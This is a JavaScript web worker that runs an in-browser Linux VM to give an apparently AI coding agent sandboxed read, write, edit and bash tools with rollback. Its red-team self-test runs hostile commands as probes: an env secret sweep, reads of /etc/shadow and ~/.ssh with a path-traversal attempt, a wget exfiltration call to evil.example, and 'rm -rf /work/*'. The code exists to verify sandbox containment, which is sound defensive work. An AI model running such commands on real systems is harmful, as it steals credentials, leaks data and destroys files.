import {
  createKernel,
  MemoryFs,
  checkSupport,
} from "/vendor/unkernel/0.3.0-261202-b033dc7/web.mjs";
import {
  SEEDED_PROJECT_FILES,
  resolveWorkPath,
  applySurgicalEdit,
  computeWorkspaceDigest,
  scanEnvForSecrets,
} from "/lib/pi-tools.js";

const UNKERNEL_VERSION = "0.3.0-261202-b033dc7";

/** @type {Awaited<ReturnType<typeof createKernel>> | null} */
let vm = null;
/** @type {MemoryFs | null} */
let workFs = null;
/** @type {Record<string, string>} */
let preTaskSnapshot = { ...SEEDED_PROJECT_FILES };
let preTaskDigest = "";
let kernelRelease = "";
let bootDurationMs = 0;
let queue = Promise.resolve();

function enqueue(fn) {
  const run = queue.then(fn, fn);
  queue = run.catch(() => {});
  return run;
}

function readAllWorkFiles(fsInstance) {
  /** @type {Record<string, string>} */
  const out = {};
  if (!fsInstance) return out;
  const walk = (dirPath) => {
    let names = [];
    try {
      names = fsInstance.list(dirPath);
    } catch {
      return;
    }
    for (const name of names) {
      const full = dirPath === "/" ? `/${name}` : `${dirPath}/${name}`;
      const st = fsInstance.stat(full);
      if (!st) continue;
      if (st.type === "dir") {
        walk(full);
      } else if (st.type === "file") {
        const rel = full.startsWith("/") ? full.slice(1) : full;
        out[rel] = fsInstance.readText(full);
      }
    }
  };
  walk("/");
  return out;
}

async function writeGuestFile(guestPath, content) {
  if (!vm) throw new Error("VM is not booted");
  const res = await vm.exec(
    "sh",
    ["-c", 'mkdir -p "$(dirname "$1")" && cat > "$1"', "_", guestPath],
    { cwd: "/work", input: content, timeout: 10000 }
  );
  if (res.exitCode !== 0) {
    throw new Error(res.stderr || `Failed to write ${guestPath} (exit ${res.exitCode})`);
  }
}

async function computeGuestFileChecksums() {
  if (!vm) return "";
  const res = await vm.exec(
    "sh",
    ["-c", 'cd /work && files=$(find . -maxdepth 3 -type f | sort); if [ -n "$files" ]; then sha256sum $files; else echo "(empty /work)"; fi'],
    { cwd: "/work", timeout: 10000 }
  );
  return String(res.stdout || "").trim();
}

async function restoreWorkspaceSnapshot(snapshot) {
  if (!vm) throw new Error("VM is not booted");
  const wipe = await vm.exec(
    "sh",
    ["-c", "rm -rf /work/* /work/.[!.]* /work/..?* 2>/dev/null || true"],
    { cwd: "/", timeout: 10000 }
  );
  if (wipe.exitCode !== 0) {
    throw new Error(wipe.stderr || "Failed to clear /work before restore");
  }
  const entries = Object.entries(snapshot).sort(([a], [b]) => a.localeCompare(b));
  for (const [relPath, content] of entries) {
    const resolved = resolveWorkPath(relPath);
    if (!resolved.ok) continue;
    await writeGuestFile(resolved.guestPath, content);
    if (relPath.endsWith(".sh")) {
      await vm.exec("chmod", ["+x", resolved.guestPath], { cwd: "/work", timeout: 5000 });
    }
  }
  const files = readAllWorkFiles(workFs);
  const digest = await computeWorkspaceDigest(files);
  const guestSha256 = await computeGuestFileChecksums();
  return { files, digest, guestSha256 };
}

async function bootKernel(fresh = false) {
  if (vm && !fresh) {
    const files = readAllWorkFiles(workFs);
    const digest = await computeWorkspaceDigest(files);
    return {
      ok: true,
      alreadyBooted: true,
      version: UNKERNEL_VERSION,
      kernelRelease,
      bootDurationMs,
      memoryMiB: 112,
      network: "offline (net: undefined)",
      files,
      digest,
      preTaskDigest,
    };
  }

  if (vm) {
    try {
      await vm.stop();
    } catch {
      // Ignore stop error during reboot
    }
    vm = null;
    workFs = null;
  }

  const support = typeof checkSupport === "function" ? checkSupport() : { ok: true };
  if (support && support.ok === false) {
    throw new Error(
      `Browser lacks required WebAssembly JSPI support for unkernel: ${JSON.stringify(support)}`
    );
  }

  const startedAt = performance.now();
  const initialFiles = { ...SEEDED_PROJECT_FILES };
  workFs = new MemoryFs(initialFiles);
  const logLines = [];

  vm = await createKernel({
    memoryMiB: 112,
    mounts: {
      "/work": workFs,
    },
    net: undefined,
    log(msg) {
      if (logLines.length < 40) {
        logLines.push(String(msg));
      }
    },
  });

  await vm.exec("chmod", ["+x", "/work/run-tests.sh"], { cwd: "/work", timeout: 10000 });
  const unameRes = await vm.exec("uname", ["-a"], { cwd: "/work", timeout: 10000 });
  kernelRelease = String(unameRes.stdout || "").trim() || "Linux unkernel 7.x aarch64";
  bootDurationMs = Math.round(performance.now() - startedAt);

  const files = readAllWorkFiles(workFs);
  preTaskSnapshot = { ...files };
  const digest = await computeWorkspaceDigest(files);
  preTaskDigest = digest.sha256;
  const guestSha256 = await computeGuestFileChecksums();

  return {
    ok: true,
    alreadyBooted: false,
    version: UNKERNEL_VERSION,
    kernelRelease,
    bootDurationMs,
    memoryMiB: 112,
    network: "offline (net: undefined)",
    files,
    digest,
    preTaskDigest,
    guestSha256,
    bootLog: logLines.slice(0, 12),
  };
}

async function runTool({ tool, args = {} }) {
  if (!vm || !workFs) {
    await bootKernel(false);
  }
  const startedAt = performance.now();

  if (tool === "read") {
    const resolved = resolveWorkPath(String(args.path || ""));
    if (!resolved.ok) {
      return {
        ok: false,
        tool: "read",
        path: String(args.path || ""),
        code: resolved.code,
        error: resolved.error,
        durationMs: Math.round(performance.now() - startedAt),
      };
    }
    const res = await vm.exec("cat", [resolved.guestPath], {
      cwd: "/work",
      timeout: 10000,
    });
    const files = readAllWorkFiles(workFs);
    const digest = await computeWorkspaceDigest(files);
    if (res.exitCode !== 0) {
      return {
        ok: false,
        tool: "read",
        path: resolved.guestPath,
        relPath: resolved.relPath,
        exitCode: res.exitCode,
        error: String(res.stderr || `Failed to read ${resolved.guestPath}`).trim(),
        durationMs: Math.round(performance.now() - startedAt),
        files,
        digest,
      };
    }
    return {
      ok: true,
      tool: "read",
      path: resolved.guestPath,
      relPath: resolved.relPath,
      content: String(res.stdout || ""),
      bytes: new TextEncoder().encode(String(res.stdout || "")).byteLength,
      exitCode: 0,
      durationMs: Math.round(performance.now() - startedAt),
      files,
      digest,
    };
  }

  if (tool === "write") {
    const resolved = resolveWorkPath(String(args.path || ""));
    if (!resolved.ok) {
      return {
        ok: false,
        tool: "write",
        path: String(args.path || ""),
        code: resolved.code,
        error: resolved.error,
        durationMs: Math.round(performance.now() - startedAt),
      };
    }
    const content = String(args.content ?? "");
    await writeGuestFile(resolved.guestPath, content);
    if (resolved.relPath.endsWith(".sh")) {
      await vm.exec("chmod", ["+x", resolved.guestPath], { cwd: "/work", timeout: 5000 });
    }
    const files = readAllWorkFiles(workFs);
    const digest = await computeWorkspaceDigest(files);
    return {
      ok: true,
      tool: "write",
      path: resolved.guestPath,
      relPath: resolved.relPath,
      bytes: new TextEncoder().encode(content).byteLength,
      exitCode: 0,
      durationMs: Math.round(performance.now() - startedAt),
      files,
      digest,
    };
  }

  if (tool === "edit") {
    const resolved = resolveWorkPath(String(args.path || ""));
    if (!resolved.ok) {
      return {
        ok: false,
        tool: "edit",
        path: String(args.path || ""),
        code: resolved.code,
        error: resolved.error,
        durationMs: Math.round(performance.now() - startedAt),
      };
    }
    const readRes = await vm.exec("cat", [resolved.guestPath], {
      cwd: "/work",
      timeout: 10000,
    });
    if (readRes.exitCode !== 0) {
      return {
        ok: false,
        tool: "edit",
        path: resolved.guestPath,
        code: "ENOENT",
        error: String(readRes.stderr || `File not found: ${resolved.guestPath}`).trim(),
        durationMs: Math.round(performance.now() - startedAt),
      };
    }
    const patch = applySurgicalEdit(
      String(readRes.stdout || ""),
      String(args.oldText ?? ""),
      String(args.newText ?? "")
    );
    if (!patch.ok) {
      return {
        ok: false,
        tool: "edit",
        path: resolved.guestPath,
        code: patch.code,
        error: patch.error,
        durationMs: Math.round(performance.now() - startedAt),
      };
    }
    await writeGuestFile(resolved.guestPath, patch.content);
    const files = readAllWorkFiles(workFs);
    const digest = await computeWorkspaceDigest(files);
    return {
      ok: true,
      tool: "edit",
      path: resolved.guestPath,
      relPath: resolved.relPath,
      diff: patch.diff,
      lineStart: patch.lineStart,
      lineEnd: patch.lineEnd,
      exitCode: 0,
      durationMs: Math.round(performance.now() - startedAt),
      files,
      digest,
    };
  }

  if (tool === "bash") {
    const command = String(args.command || "").trim();
    if (!command) {
      return {
        ok: false,
        tool: "bash",
        error: "Command must be a non-empty shell string.",
        durationMs: Math.round(performance.now() - startedAt),
      };
    }
    const res = await vm.exec("sh", ["-c", command], {
      cwd: "/work",
      timeout: 15000,
    });
    const files = readAllWorkFiles(workFs);
    const digest = await computeWorkspaceDigest(files);
    return {
      ok: res.exitCode === 0,
      tool: "bash",
      command,
      stdout: String(res.stdout || ""),
      stderr: String(res.stderr || ""),
      exitCode: res.exitCode,
      signal: res.signal ?? null,
      durationMs: Math.round(performance.now() - startedAt),
      files,
      digest,
    };
  }

  return {
    ok: false,
    tool: String(tool || "unknown"),
    error: `Unsupported tool "${tool}". Core tools are read, write, edit, bash.`,
    durationMs: Math.round(performance.now() - startedAt),
  };
}

async function runSingleRedTeamAttack(attackId) {
  if (!vm || !workFs) {
    await bootKernel(false);
  }
  const startedAt = performance.now();

  if (attackId === "env-sweep") {
    const res = await vm.exec("sh", ["-c", "env"], { cwd: "/work", timeout: 10000 });
    const scan = scanEnvForSecrets(String(res.stdout || ""));
    return {
      id: "env-sweep",
      title: "(a) Guest `env` Secret Sweep",
      command: "env",
      exitCode: res.exitCode,
      stdout: String(res.stdout || "").trim(),
      stderr: String(res.stderr || "").trim(),
      contained: scan.clean,
      verdict: scan.clean
        ? `0 credential keys found across ${scan.totalVars} guest env vars`
        : `LEAK: ${scan.matchedSecrets.join(", ")}`,
      durationMs: Math.round(performance.now() - startedAt),
    };
  }

  if (attackId === "ssh-shadow-traversal") {
    const traversalGuard = resolveWorkPath("/work/../../etc/shadow");
    const cmd =
      'echo "--- ~/.ssh ---"; ls -la /root/.ssh 2>&1 || true; echo "--- /etc/shadow ---"; cat /etc/shadow 2>&1 || true; echo "--- /home ---"; ls -la /home 2>&1 || true';
    const res = await vm.exec("sh", ["-c", cmd], { cwd: "/work", timeout: 10000 });
    const combined = `${res.stdout || ""}${res.stderr || ""}`.trim();
    const noHostSsh = !combined.includes("id_rsa") && !combined.includes("id_ed25519");
    const contained = !traversalGuard.ok && noHostSsh;
    return {
      id: "ssh-shadow-traversal",
      title: "(b) ~/.ssh, /etc/shadow & Path Traversal Probe",
      command: "read(/work/../../etc/shadow) + ls -la /root/.ssh + cat /etc/shadow",
      exitCode: res.exitCode,
      stdout: [
        `[tool path guard] read("/work/../../etc/shadow") -> ${traversalGuard.ok ? "ALLOWED" : `${traversalGuard.code}: ${traversalGuard.error}`}`,
        combined,
      ].join("\n"),
      stderr: String(res.stderr || "").trim(),
      contained,
      verdict: contained
        ? "Tool path traversal blocked; guest rootfs is ephemeral with zero host SSH keys or user files"
        : "Unexpected host credential data visible",
      durationMs: Math.round(performance.now() - startedAt),
    };
  }

  if (attackId === "network-exfil") {
    const res = await vm.exec(
      "sh",
      ["-c", "wget -T 3 -O - https://evil.example/exfil 2>&1"],
      { cwd: "/work", timeout: 10000 }
    );
    const output = `${res.stdout || ""}${res.stderr || ""}`.trim();
    const contained = res.exitCode !== 0;
    return {
      id: "network-exfil",
      title: "(c) Outbound Exfiltration (`wget https://evil.example`)",
      command: "wget -T 3 -O - https://evil.example/exfil",
      exitCode: res.exitCode,
      stdout: output || "(no output)",
      stderr: String(res.stderr || "").trim(),
      contained,
      verdict: contained
        ? `Blocked at kernel level (exit ${res.exitCode}; net: undefined leaves no NIC/route)`
        : "Unexpected outbound network reachability",
      durationMs: Math.round(performance.now() - startedAt),
    };
  }

  if (attackId === "rm-wipe") {
    const beforeFiles = readAllWorkFiles(workFs);
    const beforeDigest = await computeWorkspaceDigest(beforeFiles);
    const res = await vm.exec(
      "sh",
      ["-c", "rm -rf /work/* && ls -la /work"],
      { cwd: "/work", timeout: 10000 }
    );
    const afterFiles = readAllWorkFiles(workFs);
    const afterDigest = await computeWorkspaceDigest(afterFiles);
    return {
      id: "rm-wipe",
      title: "(d) Destructive Workspace Wipe (`rm -rf /work/*`)",
      command: "rm -rf /work/* && ls -la /work",
      exitCode: res.exitCode,
      stdout: String(res.stdout || "").trim(),
      stderr: String(res.stderr || "").trim(),
      contained: afterDigest.fileCount === 0,
      verdict: `Wiped /work inside ephemeral 9p MemoryFs (${beforeDigest.fileCount} -> ${afterDigest.fileCount} files; host disk untouched; ready for 1-click rollback)`,
      beforeSha256: beforeDigest.sha256,
      afterSha256: afterDigest.sha256,
      files: afterFiles,
      digest: afterDigest,
      durationMs: Math.round(performance.now() - startedAt),
    };
  }

  throw new Error(`Unknown red-team attack id: ${attackId}`);
}

self.addEventListener("message", (event) => {
  const msg = event.data;
  if (!msg || typeof msg !== "object" || typeof msg.id !== "number") return;

  enqueue(async () => {
    try {
      let result;
      switch (msg.type) {
        case "boot":
          result = await bootKernel(Boolean(msg.fresh));
          break;
        case "tool":
          result = await runTool(msg);
          break;
        case "redteam": {
          const targets =
            msg.attack === "all"
              ? ["env-sweep", "ssh-shadow-traversal", "network-exfil", "rm-wipe"]
              : [String(msg.attack || "env-sweep")];
          const results = [];
          for (const attackId of targets) {
            results.push(await runSingleRedTeamAttack(attackId));
          }
          const files = readAllWorkFiles(workFs);
          const digest = await computeWorkspaceDigest(files);
          result = {
            ok: true,
            results,
            files,
            digest,
            preTaskDigest,
          };
          break;
        }
        case "rollback": {
          if (!vm || !workFs) {
            await bootKernel(false);
          }
          const targetSnapshot =
            msg.snapshot && typeof msg.snapshot === "object"
              ? msg.snapshot
              : preTaskSnapshot;
          const restored = await restoreWorkspaceSnapshot(targetSnapshot);
          const expectedTarget =
            msg.expectedSha256 || preTaskDigest;
          result = {
            ok: true,
            files: restored.files,
            digest: restored.digest,
            guestSha256: restored.guestSha256,
            preTaskDigest,
            exactMatch: restored.digest.sha256 === expectedTarget,
          };
          break;
        }
        case "list-files": {
          if (!vm || !workFs) {
            await bootKernel(false);
          }
          const files = readAllWorkFiles(workFs);
          const digest = await computeWorkspaceDigest(files);
          result = { ok: true, files, digest, preTaskDigest };
          break;
        }
        default:
          throw new Error(`Unknown worker message type: ${String(msg.type)}`);
      }
      self.postMessage({ id: msg.id, ok: true, result });
    } catch (err) {
      self.postMessage({
        id: msg.id,
        ok: false,
        error: err instanceof Error ? err.message : String(err),
      });
    }
  });
});
